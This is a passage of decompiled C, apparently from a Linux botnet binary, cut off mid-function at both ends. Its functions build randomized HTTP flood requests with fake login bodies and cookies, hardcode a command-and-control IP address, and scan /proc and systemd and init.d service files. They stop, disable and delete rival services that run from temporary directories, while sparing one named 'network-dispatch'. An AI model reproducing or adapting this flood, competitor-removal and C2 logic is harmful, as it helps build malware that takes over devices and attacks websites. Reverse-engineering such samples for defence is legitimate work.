    FUN_080960d0(iVar1,local_220,0x96,0x4000);
    FUN_080929c0(iVar1);
  }
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return;
}

// ---- FUN_0804f7ed @ 0804f7ed ----
undefined4 __regparm3 FUN_0804f7ed(undefined4 param_1)

{
  undefined *puVar1;
  bool bVar2;
  bool bVar3;
  uint uVar4;
  uint uVar5;
  undefined4 uVar6;
  undefined4 uVar7;
  undefined4 uVar8;
  uint uVar9;
  int iVar10;
  int iVar11;
  char *pcVar12;
  char *pcVar13;
  char *pcVar14;
  char *extraout_ECX;
  int in_GS_OFFSET;
  undefined8 uVar15;
  char *pcVar16;
  undefined *puVar17;
  int local_1a0;
  undefined4 local_184;
  char local_180 [160];
  undefined1 local_e0 [192];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x804f7f8;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  uVar4 = FUN_0804da36();
  uVar4 = uVar4 % 100;
  if (uVar4 < 0x32) {
    bVar2 = false;
    pcVar14 = "GET";
  }
  else if (uVar4 < 0x46) {
    bVar2 = true;
    pcVar14 = "POST";
  }
  else if (uVar4 < 0x50) {
    bVar2 = false;
    pcVar14 = "HEAD";
  }
  else if (uVar4 < 0x56) {
    pcVar14 = "OPTIONS";
    bVar2 = false;
  }
  else if (uVar4 < 0x5c) {
    bVar2 = true;
    pcVar14 = "PUT";
  }
  else if (uVar4 < 0x60) {
    bVar2 = true;
    pcVar14 = "PATCH";
  }
  else {
    pcVar14 = "DELETE";
    bVar2 = false;
  }
  uVar4 = FUN_0804da36();
  uVar4 = uVar4 % 10;
  pcVar13 = "HTTP/1.1";
  if (uVar4 == 0) {
    pcVar13 = "HTTP/1.0";
  }
  uVar5 = FUN_0804da36();
  puVar1 = (&PTR_s_google_com_0818cdc0)[uVar5 % 0xc];
  uVar5 = FUN_0804da36();
  if (uVar5 % 100 < 0x2d) {
    uVar5 = FUN_0804da36();
    puVar17 = (&PTR_DAT_0818cc40)[uVar5 % 0xe];
LAB_0804f93a:
    FUN_0806b070(local_180,0xa0,"%s",puVar17);
  }
  else {
    if (uVar5 % 100 < 0x46) {
      uVar5 = FUN_0804da36();
      puVar17 = (&PTR_s__wp_login_php_0818cc20)[uVar5 & 7];
      goto LAB_0804f93a;
    }
    uVar6 = FUN_0804da36();
    uVar5 = FUN_0804da36();
    uVar9 = FUN_0804da36();
    FUN_08096720(local_180,0xa0,2,0xa0,"%s%cid=%u&ref=home",
                 (&PTR_s__api_v1_users_0818cc00)[uVar9 & 7],
                 (-(uint)((uVar5 & 1) == 0) & 0xffffffe7) + 0x3f,uVar6);
  }
  if (bVar2) {
    uVar5 = FUN_0804da36();
    if ((uVar5 & 1) == 0) {
      uVar5 = FUN_0804da36();
      uVar6 = FUN_0804da36();
      uVar9 = FUN_0804da36();
      local_1a0 = FUN_08096720(local_e0,0xc0,2,0xc0,"email=u%u@m.example&pass=%08x&remember=%d",
                               uVar9 % 9999999,uVar6,uVar5 & 1);
      bVar3 = false;
    }
    else {
      uVar6 = FUN_0808f630(0);
      uVar7 = FUN_0804da36();
      uVar8 = FUN_0804da36();
      local_1a0 = FUN_08096720(local_e0,0xc0,2,0xc0,"{\"user\":\"%u\",\"sid\":\"%08x\",\"ts\":%lu}",
                               uVar8,uVar7,uVar6);
      bVar3 = bVar2;
    }
  }
  else {
    local_1a0 = 0;
    bVar3 = false;
  }
  local_184 = 0;
  pcVar12 = (char *)&local_184;
  pcVar16 = local_180;
  iVar11 = local_1a0;
  iVar10 = FUN_0804f798(param_1,0x800,pcVar12,"%s %s %s\r\n",pcVar14,pcVar16,pcVar13,local_1a0);
  if ((iVar10 == 0) &&
     (iVar11 = FUN_0804f798(param_1,0x800,pcVar12,"Host: %s\r\n",puVar1,pcVar16,pcVar13,iVar11),
     iVar11 == 0)) {
    uVar5 = FUN_0804da36();
    iVar11 = FUN_0804f798(param_1,0x800,pcVar12,"User-Agent: %s\r\n",
                          (&PTR_s_Mozilla_5_0__Windows_NT_10_0__Wi_0818cd80)[uVar5 % 10],pcVar16,
                          pcVar13);
    if (iVar11 == 0) {
      uVar5 = FUN_0804da36();
      uVar5 = uVar5 % 100;
      if (uVar5 < 0x2d) {
        pcVar14 = 
        "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8\r\n"
        ;
LAB_0804fb85:
        pcVar16 = (char *)0x800;
        iVar11 = FUN_0804f798(param_1,0x800,pcVar12,pcVar14);
        pcVar13 = pcVar12;
      }
      else {
        if (uVar5 < 0x3c) {
          pcVar14 = "Accept: application/json, text/plain, */*\r\n";
          goto LAB_0804fb85;
        }
        if (0x4a < uVar5) {
          pcVar14 = 
          "Accept: image/avif,image/webp,image/png,image/svg+xml,image/*;q=0.8,*/*;q=0.5\r\n";
          goto LAB_0804fb85;
        }
        uVar5 = FUN_0804da36();
        pcVar14 = "*/*";
        if ((uVar5 & 1) != 0) {
          pcVar14 = "text/css,*/*;q=0.1";
        }
        iVar11 = FUN_0804f798(param_1,0x800,pcVar12,"Accept: %s\r\n",pcVar14);
      }
      if (iVar11 == 0) {
        uVar5 = FUN_0804da36();
        iVar11 = FUN_0804f798(param_1,0x800,&local_184,"Accept-Language: %s\r\n",
                              (&PTR_s_en_US_en_q_0_9_0818cd60)[uVar5 & 7]);
        if (iVar11 == 0) {
          if (uVar4 == 0) {
            uVar5 = FUN_0804da36();
            uVar5 = uVar5 % 3;
            pcVar14 = "gzip, deflate";
          }
          else {
            uVar5 = FUN_0804da36();
            uVar5 = uVar5 % 0xf;
            pcVar14 = "gzip, deflate, br";
          }
          if (uVar5 == 0) {
            pcVar14 = "identity";
          }
          iVar11 = FUN_0804f798(param_1,0x800,&local_184,"Accept-Encoding: %s\r\n",pcVar14);
          if (iVar11 == 0) {
            uVar5 = FUN_0804da36();
            pcVar14 = "close";
            if (uVar5 % 100 < (-(uint)(uVar4 == 0) & 0xffffffdd) + 0x4b) {
              pcVar14 = "keep-alive";
            }
            iVar11 = FUN_0804f798(param_1,0x800,&local_184,"Connection: %s\r\n",pcVar14);
            if (iVar11 == 0) {
              uVar4 = FUN_0804da36();
              if (uVar4 % 3 == 0) {
                uVar4 = FUN_0804da36();
                iVar11 = FUN_0804f798(param_1,0x800,&local_184,"Cache-Control: max-age=%u\r\n",
                                      uVar4 % 0xe10);
                if (iVar11 != 0) goto LAB_0804fac1;
              }
              uVar4 = FUN_0804da36();
              if ((uVar4 & 1) == 0) {
                pcVar13 = (char *)&local_184;
                pcVar16 = (char *)0x800;
                iVar11 = FUN_0804f798(param_1,0x800,pcVar13,"Upgrade-Insecure-Requests: 1\r\n");
                if (iVar11 != 0) goto LAB_0804fac1;
              }
              uVar4 = FUN_0804da36();
              uVar4 = uVar4 & 3;
              if (uVar4 == 0) {
                if (bVar2) {
                  pcVar14 = "empty";
                }
                else {
                  uVar4 = FUN_0804da36();
                  pcVar14 = "image";
                  if ((uVar4 & 1) != 0) {
                    pcVar14 = "document";
                  }
                }
                pcVar12 = "Sec-Fetch-Dest: %s\r\n";
LAB_0804fd9f:
                iVar11 = FUN_0804f798(param_1,0x800,&local_184,pcVar12,pcVar14);
                if (iVar11 != 0) goto LAB_0804fac1;
              }
              else {
                if (uVar4 == 1) {
                  uVar4 = FUN_0804da36();
                  pcVar14 = "cors";
                  if ((uVar4 & 1) != 0) {
                    pcVar14 = "navigate";
                  }
                  pcVar12 = "Sec-Fetch-Mode: %s\r\n";
                  goto LAB_0804fd9f;
                }
                if (uVar4 == 2) {
                  uVar4 = FUN_0804da36();
                  pcVar14 = "cross-site";
                  if ((uVar4 & 1) != 0) {
                    pcVar14 = "same-origin";
                  }
                  pcVar12 = "Sec-Fetch-Site: %s\r\n";
                  goto LAB_0804fd9f;
                }
              }
              if (bVar2) {
                uVar4 = FUN_0804da36();
                if ((uVar4 & 1) == 0) {
                  pcVar14 = "Origin: http://%s\r\n";
LAB_0804fe1e:
                  iVar11 = FUN_0804f798(param_1,0x800,&local_184,pcVar14,puVar1,pcVar16,pcVar13);
                  if (iVar11 != 0) goto LAB_0804fac1;
                }
              }
              else {
                uVar4 = FUN_0804da36();
                if ((uVar4 & 1) == 0) {
                  uVar4 = FUN_0804da36();
                  pcVar16 = "login";
                  if ((uVar4 & 1) != 0) {
                    pcVar16 = "index.html";
                  }
                  pcVar14 = "Referer: http://%s/%s\r\n";
                  pcVar13 = extraout_ECX;
                  goto LAB_0804fe1e;
                }
              }
              uVar4 = FUN_0804da36();
              if (uVar4 % 3 == 0) {
                pcVar13 = (char *)FUN_0804da36();
                pcVar16 = (char *)FUN_0804da36();
                uVar15 = FUN_0804da36();
                iVar11 = FUN_0804f798(param_1,0x800,&local_184,
                                      "Cookie: __gid=%08x; phpsessid=%08x; uid=%u\r\n",(int)uVar15,
                                      pcVar16,pcVar13,(int)((ulonglong)uVar15 >> 0x20));
                if (iVar11 != 0) goto LAB_0804fac1;
              }
              if (bVar2) {
                pcVar14 = "application/x-www-form-urlencoded";
                if (bVar3) {
                  pcVar14 = "application/json";
                }
                iVar11 = FUN_0804f798(param_1,0x800,&local_184,"Content-Type: %s\r\n",pcVar14,
                                      pcVar16,pcVar13);
                if ((iVar11 != 0) ||
                   (iVar11 = FUN_0804f798(param_1,0x800,&local_184,"Content-Length: %zu\r\n",
                                          local_1a0,pcVar16,pcVar13), iVar11 != 0))
                goto LAB_0804fac1;
              }
              iVar11 = FUN_0804f798(param_1,0x800,&local_184,"\r\n");
              if ((iVar11 == 0) &&
                 (((uVar6 = local_184, local_1a0 == 0 || (!bVar2)) ||
                  (iVar11 = FUN_0804f798(param_1,0x800,&local_184,"%s",local_e0), uVar6 = local_184,
                  iVar11 == 0)))) goto LAB_0804ff51;
            }
          }
        }
      }
    }
  }
LAB_0804fac1:
  uVar6 = 0xffffffff;
LAB_0804ff51:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return uVar6;
  }
  FUN_08096780();
}

// ---- FUN_0805257d @ 0805257d ----
void FUN_0805257d(int param_1,ushort param_2,int param_3)

{
  bool bVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  int iVar6;
  undefined4 extraout_ECX;
  uint uVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  int in_GS_OFFSET;
  bool bVar10;
  byte bVar11;
  undefined8 uVar12;
  undefined4 uVar13;
  undefined4 local_728 [32];
  undefined4 local_6a8 [64];
  undefined1 local_5a8 [512];
  undefined1 local_3a8 [64];
  uint local_368;
  int local_364;
  undefined1 local_360 [64];
  undefined4 local_320 [64];
  undefined4 local_220 [128];
  int local_20;
  undefined4 uStack_14;
  
  bVar11 = 0;
  uStack_14 = 0x8052592;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  FUN_08069280(0xd,1);
  puVar8 = local_320;
  for (iVar6 = 0x40; iVar6 != 0; iVar6 = iVar6 + -1) {
    *puVar8 = 0;
    puVar8 = puVar8 + (uint)bVar11 * -2 + 1;
  }
  puVar8 = local_220;
  for (iVar6 = 0x80; iVar6 != 0; iVar6 = iVar6 + -1) {
    *puVar8 = 0;
    puVar8 = puVar8 + (uint)bVar11 * -2 + 1;
  }
  iVar6 = FUN_08087140(param_1,"http://",7);
  if (iVar6 == 0) {
    param_1 = param_1 + 7;
    bVar10 = true;
    bVar1 = false;
  }
  else {
    iVar6 = FUN_08087140(param_1,"https://",8,0);
    bVar10 = iVar6 == 0;
    if (bVar10) {
      param_1 = param_1 + 8;
    }
    bVar1 = true;
  }
  puVar2 = (undefined *)thunk_FUN_080841d0(param_1,0x2f,puVar8,puVar8);
  puVar3 = (undefined *)thunk_FUN_080841d0(param_1,0x3a);
  if (puVar3 == (undefined *)0x0) {
    if (puVar2 == (undefined *)0x0) {
      FUN_0804c4f9(local_320,param_1,0,0);
      if (param_2 == 0) {
        uVar7 = (-(uint)!(bool)(bVar1 & bVar10) & 0xfffffe95) + 0x1bb;
      }
      else {
        uVar7 = (uint)param_2;
      }
      puVar2 = &DAT_081453da;
      uVar5 = 0;
      goto LAB_080527c7;
    }
  }
  else if ((puVar2 == (undefined *)0x0) || (puVar3 < puVar2)) {
    iVar6 = (int)puVar3 - param_1;
    if (0xff < iVar6) {
      iVar6 = 0xff;
    }
    FUN_080965e0(local_320,param_1,iVar6,0x100);
    *(undefined1 *)((int)local_320 + iVar6) = 0;
    uVar12 = FUN_080697a0(puVar3 + 1);
    uVar7 = (uint)uVar12;
    if ((int)uVar7 < 1) {
      if (param_2 == 0) {
        uVar7 = (-(uint)!bVar1 & 0xfffffe95) + 0x1bb;
      }
      else {
        uVar7 = (uint)param_2;
      }
    }
    uVar5 = extraout_ECX;
    if (puVar2 == (undefined *)0x0) {
      puVar2 = &DAT_081453da;
      uVar5 = (int)((ulonglong)uVar12 >> 0x20);
    }
    goto LAB_080527c7;
  }
  iVar6 = (int)puVar2 - param_1;
  if (0xff < iVar6) {
    iVar6 = 0xff;
  }
  uVar5 = FUN_080965e0(local_320,param_1,iVar6,0x100);
  *(undefined1 *)((int)local_320 + iVar6) = 0;
  if (param_2 == 0) {
    uVar7 = (-(uint)!bVar1 & 0xfffffe95) + 0x1bb;
  }
  else {
    uVar7 = (uint)param_2;
  }
LAB_080527c7:
  uVar13 = uVar5;
  FUN_0804c4f9(local_220,puVar2,uVar5,uVar5);
  iVar6 = FUN_0804c9fa(local_320);
  if (iVar6 != 0) {
    uVar4 = FUN_08096800(iVar6);
    FUN_0804c4f9(local_360,uVar4,uVar5,uVar13);
    FUN_0804c4f9(local_6a8,local_320);
    FUN_0804c4f9(local_5a8,local_220);
    FUN_0804c4f9(local_3a8,local_360);
    local_368 = uVar7;
    local_364 = FUN_0808f630(0);
    local_364 = local_364 + param_3;
    puVar8 = local_728;
    do {
      puVar9 = puVar8 + 1;
      uVar5 = FUN_0807ad40(puVar8,0,&DAT_0804e43f,local_6a8);
      puVar8 = puVar9;
    } while (puVar9 != local_6a8);
    iVar6 = 0;
    do {
      puVar8 = local_728 + iVar6;
      iVar6 = iVar6 + 1;
      uVar5 = FUN_0807c000(*puVar8,0,uVar5,uVar5);
    } while (iVar6 != 0x20);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
  FUN_08096780();
}

// ---- FUN_080528c5 @ 080528c5 ----
undefined4 FUN_080528c5(undefined4 *param_1)

{
  undefined4 uVar1;
  
  uVar1 = 0xffffffff;
  if (param_1 != (undefined4 *)0x0) {
    *param_1 = 0x6f1a0002;
    uVar1 = FUN_08096a70("45.61.161.207");
    param_1[1] = uVar1;
    uVar1 = 0;
  }
  return uVar1;
}

// ---- FUN_08052c28 @ 08052c28 ----
undefined8 __regparm3 FUN_08052c28(undefined4 param_1)

{
  uint uVar1;
  
  uVar1 = FUN_0804da36();
  return CONCAT44(param_1,(&PTR_s_gzip__deflate__br_0818d240)[uVar1 % 0x3b]);
}

// ---- FUN_08053fa4 @ 08053fa4 ----
void __regparm3 FUN_08053fa4(undefined4 param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  undefined8 uVar3;
  
  uVar3 = FUN_08094fd0(0x163,param_1,param_2,0);
  uVar2 = (undefined4)((ulonglong)uVar3 >> 0x20);
  if ((int)uVar3 != param_2) {
    iVar1 = FUN_080934c0("/dev/urandom",0,uVar2,uVar2);
    if (-1 < iVar1) {
      FUN_08093540(iVar1,param_1,param_2,iVar1);
      FUN_080929c0(iVar1);
    }
  }
  return;
}

// ---- FUN_0805940f @ 0805940f ----
bool __regparm3 FUN_0805940f(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 extraout_ECX;
  undefined8 uVar2;
  
  iVar1 = FUN_0804c71e(param_1,param_2,"/usr/lib/");
  if ((((iVar1 == -1) && (iVar1 = FUN_0804c71e(param_1,param_2,"/lib/systemd",0), iVar1 == -1)) &&
      (iVar1 = FUN_0804c71e(param_1,param_2,&DAT_08141b5a,0), iVar1 == -1)) &&
     (iVar1 = FUN_0804c71e(param_1,param_2,&DAT_08141b65,0), iVar1 == -1)) {
    uVar2 = FUN_0804c71e(param_1,param_2,"/usr/local/",extraout_ECX);
    if (((int)uVar2 == -1) &&
       (iVar1 = FUN_0804c71e(param_1,param_2,"/sbin/",(int)((ulonglong)uVar2 >> 0x20)), iVar1 == -1)
       ) {
      iVar1 = FUN_0804c71e(param_1,param_2,"/bin/",0);
      return iVar1 != -1;
    }
  }
  return true;
}

// ---- FUN_08059516 @ 08059516 ----
bool __regparm3 FUN_08059516(undefined4 param_1,int param_2)

{
  bool bVar1;
  int iVar2;
  undefined4 extraout_ECX;
  undefined8 uVar3;
  
  if (param_2 < 1) {
    bVar1 = false;
  }
  else {
    iVar2 = FUN_0804c71e(param_1,param_2,"/tmp/",param_1);
    if ((((iVar2 == -1) && (iVar2 = FUN_0804c71e(param_1,param_2,&DAT_08141b7b,0), iVar2 == -1)) &&
        (iVar2 = FUN_0804c71e(param_1,param_2,"/dev/shm/",0), iVar2 == -1)) &&
       (iVar2 = FUN_0804c71e(param_1,param_2,"/var/run/",0), iVar2 == -1)) {
      uVar3 = FUN_0804c71e(param_1,param_2,"/data/local/tmp",extraout_ECX);
      if (((int)uVar3 == -1) &&
         (iVar2 = FUN_0804c71e(param_1,param_2,"/mnt/",(int)((ulonglong)uVar3 >> 0x20)), iVar2 == -1
         )) {
        iVar2 = FUN_0804c71e(param_1,param_2,&DAT_08141baf,0);
        return iVar2 != -1;
      }
    }
    bVar1 = true;
  }
  return bVar1;
}

// ---- FUN_080595e3 @ 080595e3 ----
bool __regparm3 FUN_080595e3(undefined4 param_1,int param_2,undefined4 param_3)

{
  int iVar1;
  bool bVar2;
  undefined8 uVar3;
  
  if (param_2 < 7) {
    return false;
  }
  uVar3 = FUN_0804c71e(param_1,param_2,&DAT_08141bb2,param_3);
  if ((int)uVar3 == -1) {
    if (param_2 < 9) {
      iVar1 = 0;
      if (param_2 != 8) {
        return false;
      }
    }
    else {
      iVar1 = FUN_0804c71e(param_1,param_2,"/dev/shm/",(int)((ulonglong)uVar3 >> 0x20));
      iVar1 = iVar1 + 1;
      if (iVar1 != 0) goto LAB_08059619;
    }
    iVar1 = FUN_0804c71e(param_1,param_2,"/dev/fd/",iVar1);
    bVar2 = iVar1 != -1;
  }
  else {
LAB_08059619:
    bVar2 = true;
  }
  return bVar2;
}

// ---- FUN_0805988a @ 0805988a ----
undefined4 __regparm3 FUN_0805988a(undefined4 param_1)

{
  undefined1 *puVar1;
  char cVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  char *pcVar6;
  int in_GS_OFFSET;
  undefined8 uVar7;
  char local_1220 [512];
  undefined1 local_1020 [4096];
  int local_20;
  
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar3 = FUN_0804c4f9(local_1020,"/proc/");
  puVar1 = local_1020 + iVar3;
  iVar3 = FUN_0804c4f9(puVar1,param_1);
  FUN_0804c4f9(puVar1 + iVar3,"/status");
  uVar7 = FUN_080934c0(local_1020,0);
  iVar3 = (int)uVar7;
  if (-1 < iVar3) {
    pcVar6 = local_1220;
    iVar5 = FUN_08093540(iVar3,pcVar6,0x1ff,(int)((ulonglong)uVar7 >> 0x20));
    cVar2 = FUN_080929c0(iVar3);
    if (0 < iVar5) {
      local_1220[iVar5] = '\0';
      for (; *pcVar6 != '\0'; pcVar6 = pcVar6 + (cVar2 != '\0')) {
        iVar3 = FUN_0804c47d(pcVar6,"PPid:",5,cVar2);
        if (iVar3 != 0) {
          for (pcVar6 = pcVar6 + 5; (*pcVar6 == ' ' || (*pcVar6 == '\t')); pcVar6 = pcVar6 + 1) {
          }
          uVar4 = FUN_080697a0(pcVar6);
          goto LAB_0805998e;
        }
        while( true ) {
          cVar2 = *pcVar6;
          if ((cVar2 == '\0') || (cVar2 == '\n')) break;
          pcVar6 = pcVar6 + 1;
        }
      }
    }
  }
  uVar4 = 0;
LAB_0805998e:
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return uVar4;
}

// ---- FUN_080599a7 @ 080599a7 ----
void __regparm3 FUN_080599a7(int param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar1 = FUN_0808faf0("/proc");
  if (iVar1 != 0) {
    while( true ) {
      iVar2 = FUN_0808fc00(iVar1);
      if (iVar2 == 0) break;
      if ((byte)(*(char *)(iVar2 + 0xb) - 0x30U) < 10) {
        iVar3 = FUN_0805988a();
        if (iVar3 == param_1) {
          iVar2 = FUN_080697a0(iVar2 + 0xb);
          if (1 < iVar2) {
            iVar3 = FUN_08090a30();
            if (iVar3 != iVar2) {
              iVar3 = FUN_08090a40();
              if (iVar3 != iVar2) {
                FUN_08069650(iVar2,9,iVar3,iVar3);
              }
            }
          }
        }
      }
    }
    FUN_0808f8a0(iVar1);
  }
  return;
}

// ---- FUN_08059fa9 @ 08059fa9 ----
undefined4 __regparm3 FUN_08059fa9(undefined4 param_1)

{
  int iVar1;
  
  if (DAT_08198984 < 1) {
    iVar1 = FUN_08093570("/proc/self/exe",&DAT_081989a0,0xfff,param_1);
    if (iVar1 < 1) {
      return 0;
    }
    (&DAT_081989a0)[iVar1] = 0;
    DAT_08198984 = iVar1;
  }
  return 1;
}

// ---- FUN_0805a17d @ 0805a17d ----
void FUN_0805a17d(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined4 *puVar5;
  int in_GS_OFFSET;
  byte bVar6;
  undefined1 *puVar7;
  undefined1 local_1620 [512];
  undefined4 local_1420 [128];
  undefined1 local_1220 [512];
  undefined1 local_1020 [4096];
  int local_20;
  
  bVar6 = 0;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar2 = FUN_0808faf0("/etc/systemd/system");
  if (iVar2 != 0) {
LAB_0805a1dc:
    iVar3 = FUN_0808fc00(iVar2);
    if (iVar3 != 0) {
      if (*(char *)(iVar3 + 0xb) != '.') {
        iVar1 = iVar3 + 0xb;
        iVar3 = FUN_08084a50(iVar1,".service",iVar3,iVar3);
        if (iVar3 != 0) {
          FUN_08096720(local_1620,0x200,2,0x200,"/etc/systemd/system/%s",iVar1,iVar3,iVar3);
          puVar7 = local_1020;
          iVar3 = FUN_08059b81(puVar7);
          if (0 < iVar3) {
            local_1020[iVar3] = 0;
            iVar3 = FUN_08084a50(puVar7,"ExecStart",iVar3,iVar3);
            if (iVar3 != 0) {
              puVar5 = local_1420;
              for (iVar4 = 0x80; iVar4 != 0; iVar4 = iVar4 + -1) {
                *puVar5 = 0;
                puVar5 = puVar5 + (uint)bVar6 * -2 + 1;
              }
              iVar3 = FUN_0806af70(iVar3,"ExecStart=%511s",local_1420,puVar5);
              if (iVar3 == 1) {
                FUN_0808e9b0(local_1420);
                iVar3 = FUN_080594cf();
                if (iVar3 == 0) {
                  FUN_0808e9b0(local_1420);
                  iVar3 = FUN_08059516();
                  if (iVar3 == 0) {
                    FUN_0808e9b0(local_1420);
                    iVar3 = FUN_080595e3();
                    if (iVar3 == 0) goto LAB_0805a1dc;
                  }
                }
                FUN_08096720(local_1220,0x200,2,0x200,"systemctl stop %s",iVar1,iVar3,iVar3);
                FUN_0806ab80(local_1220);
                FUN_08096720(local_1220,0x200,2,0x200,"systemctl disable %s",iVar1);
                FUN_0806ab80(local_1220);
                FUN_0805a000();
                FUN_08093790(local_1620);
              }
            }
          }
        }
      }
      goto LAB_0805a1dc;
    }
    FUN_0808f8a0(iVar2);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
  FUN_08096780();
}

// ---- FUN_0805a39a @ 0805a39a ----
int __regparm3 FUN_0805a39a(undefined4 param_1,undefined1 *param_2,int param_3)

{
  int iVar1;
  int iVar2;
  int in_GS_OFFSET;
  undefined1 local_60 [64];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x805a3aa;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  FUN_08096720(local_60,0x40,2,0x40,"/proc/%d/comm",param_1);
  iVar1 = FUN_080934c0(local_60,0);
  if (-1 < iVar1) {
    iVar2 = FUN_08093540(iVar1,param_2,param_3 + -1,iVar1);
    FUN_080929c0(iVar1);
    if (0 < iVar2) {
      if (param_2[iVar2 + -1] == '\n') {
        iVar2 = iVar2 + -1;
      }
      param_2[iVar2] = 0;
      goto LAB_0805a423;
    }
    *param_2 = 0;
  }
  iVar2 = 0;
LAB_0805a423:
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return iVar2;
}

// ---- FUN_0805a43e @ 0805a43e ----
int __regparm3 FUN_0805a43e(undefined4 param_1,int param_2,int param_3)

{
  int iVar1;
  int iVar2;
  int in_GS_OFFSET;
  undefined1 local_60 [64];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x805a44e;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  FUN_08096720(local_60,0x40,2,0x40,"/proc/%d/cmdline",param_1);
  iVar1 = FUN_080934c0(local_60,0);
  if (-1 < iVar1) {
    iVar2 = FUN_08093540(iVar1,param_2,param_3 + -1,iVar1);
    FUN_080929c0(iVar1);
    if (0 < iVar2) {
      iVar1 = 0;
      do {
        if (*(char *)(param_2 + iVar1) == '\0') {
          *(undefined1 *)(param_2 + iVar1) = 0x20;
        }
        iVar1 = iVar1 + 1;
      } while (iVar1 != iVar2);
      *(undefined1 *)(param_2 + iVar2) = 0;
      goto LAB_0805a4cd;
    }
  }
  iVar2 = 0;
LAB_0805a4cd:
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return iVar2;
}

// ---- FUN_0805a4e8 @ 0805a4e8 ----
void FUN_0805a4e8(void)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  undefined4 extraout_ECX;
  undefined4 extraout_ECX_00;
  int in_GS_OFFSET;
  undefined8 uVar5;
  undefined1 *puVar6;
  undefined1 local_2040 [4096];
  undefined1 local_1040 [4128];
  int local_20;
  
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_0808faf0("/etc/systemd/system");
  if (iVar1 != 0) {
LAB_0805a54e:
    iVar2 = FUN_0808fc00(iVar1);
    if (iVar2 != 0) {
      if (*(char *)(iVar2 + 0xb) != '.') {
        iVar2 = iVar2 + 0xb;
        uVar3 = FUN_0804c3ff(iVar2);
        iVar4 = FUN_0804c71e(iVar2,uVar3,"network-dispatch");
        if (iVar4 == -1) {
          uVar3 = FUN_0804c3ff(iVar2);
          iVar4 = FUN_0804c71e(iVar2,uVar3,&DAT_081446af);
          if (iVar4 == -1) {
            uVar3 = extraout_ECX;
            FUN_08096720(local_2040,0x1000,2,0x1000,"/etc/systemd/system/%s",iVar2,extraout_ECX,
                         extraout_ECX);
            iVar4 = FUN_080596bb();
            if (iVar4 == 0) {
              uVar3 = FUN_0804c3ff(iVar2);
              iVar2 = FUN_0804c71e(iVar2,uVar3,".service");
              iVar2 = iVar2 + 1;
              if ((iVar2 == 0) || (iVar2 = FUN_080934c0(local_2040,0,iVar2,iVar2), iVar2 == -1))
              goto LAB_0805a54e;
              iVar4 = FUN_08093540(iVar2,local_1040,0x3ff,iVar2,iVar2);
              uVar3 = FUN_080929c0(iVar2);
              if (iVar4 < 1) goto LAB_0805a54e;
              local_1040[iVar4] = 0;
              iVar2 = FUN_0804c71e(local_1040,iVar4,"ExecStart",uVar3);
              if (iVar2 + 1 == 0) goto LAB_0805a54e;
              iVar2 = FUN_0804c71e(local_1040,iVar4,"/tmp",iVar2 + 1);
              if (iVar2 == -1) {
                uVar5 = FUN_0804c71e(local_1040,iVar4,"/var/tmp",extraout_ECX_00);
                if (((int)uVar5 == -1) &&
                   (iVar2 = FUN_0804c71e(local_1040,iVar4,&DAT_08141c8b,
                                         (int)((ulonglong)uVar5 >> 0x20)), iVar2 == -1))
                goto LAB_0805a54e;
              }
              puVar6 = local_2040;
            }
            else {
              puVar6 = local_1040;
              FUN_08093790(local_2040);
              FUN_08096720(puVar6,0x1020,2,0x1020,"%s.wants",local_2040,uVar3);
            }
            FUN_08093790(puVar6);
          }
        }
      }
      goto LAB_0805a54e;
    }
    FUN_0808f8a0(iVar1);
  }
  iVar1 = FUN_0808faf0("/etc/init.d");
  if (iVar1 != 0) {
    while (iVar2 = FUN_0808fc00(iVar1), iVar2 != 0) {
      if (*(char *)(iVar2 + 0xb) != '.') {
        iVar2 = iVar2 + 0xb;
        uVar3 = FUN_0804c3ff(iVar2);
        iVar4 = FUN_0804c71e(iVar2,uVar3,"network-dispatch");
        if (iVar4 == -1) {
          uVar3 = FUN_0804c3ff(iVar2);
          iVar4 = FUN_0804c71e(iVar2,uVar3,&DAT_081446af);
          if ((iVar4 == -1) && (iVar4 = FUN_080596bb(), iVar4 != 0)) {
            FUN_08096720(local_1040,0x1000,2,0x1000,"/etc/init.d/%s",iVar2,iVar4,iVar4);
            FUN_08093790(local_1040);
          }
        }
      }
    }
    FUN_0808f8a0(iVar1);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
  FUN_08096780();
}

// ---- FUN_0805aae0 @ 0805aae0 ----
undefined4 __regparm3 FUN_0805aae0(undefined4 param_1)

{
  char *pcVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  char *pcVar5;
  int in_GS_OFFSET;
  undefined8 uVar6;
  undefined1 local_260 [64];
  undefined1 local_220 [512];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x805aaf1;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  FUN_08096720(local_260,0x40,2,0x40,"/proc/%d/stat",param_1);
